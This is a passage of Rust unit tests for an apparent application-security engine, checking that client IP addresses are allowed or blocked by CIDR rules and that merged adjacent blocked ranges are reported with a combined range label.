    assert_eq!(eval_ip("198.51.100.32"), VerdictAction::Allow);
    assert_eq!(eval_ip("198.51.100.47"), VerdictAction::Allow);
    assert_eq!(eval_ip("198.51.100.48"), VerdictAction::BlockRequest);

    // Invalid `::ffff:.../80` exempts nothing.
    assert_eq!(eval_ip("198.51.100.64"), VerdictAction::BlockRequest);

    // Trailing-dot and trailing-colon prefixes match cleanly without bleeding into sibling prefixes.
    assert_eq!(eval_ip("203.0.113.9"), VerdictAction::Allow);
    assert_eq!(eval_ip("2001:db8::1"), VerdictAction::Allow);
    assert_eq!(eval_ip("2001:db80::1"), VerdictAction::BlockRequest);
}

#[test]
fn r2b_low_02_merged_adjacent_cidrs_emit_synthesized_range_label() {
    let mut policy = AppSecPolicy::default_compatible();
    policy.blocked_client_cidrs = vec![
        "198.51.100.1/32".to_string(),
        "198.51.100.2/32".to_string(),
        "2001:db8::1/128".to_string(),
        "2001:db8::2/128".to_string(),
    ];
    let engine = Engine::new(policy).unwrap();

    let v4_res = engine.check_client_ip(&RequestContext {
        client_ip: "198.51.100.2".to_string(),
        client_ip_trust: ClientIpTrust::DirectSocket,
        ..Default::default()
    });
    assert_eq!(v4_res.action, VerdictAction::BlockRequest);
    assert!(
        v4_res.detail.contains("`198.51.100.1-198.51.100.2`"),
        "merged IPv4 CIDRs must report synthesized range label, got: {}",
        v4_res.detail
    );

    let v6_res = engine.check_client_ip(&RequestContext {
        client_ip: "2001:db8::2".to_string(),
        client_ip_trust: ClientIpTrust::TrustedProxy,
        ..Default::default()
    });
    assert_eq!(v6_res.action, VerdictAction::BlockRequest);
    assert!(
        v6_res.detail.contains("`2001:db8::1-2001:db8::2`"),
        "merged IPv6 CIDRs must report synthesized range label, got: {}",
        v6_res.detail
    );
}
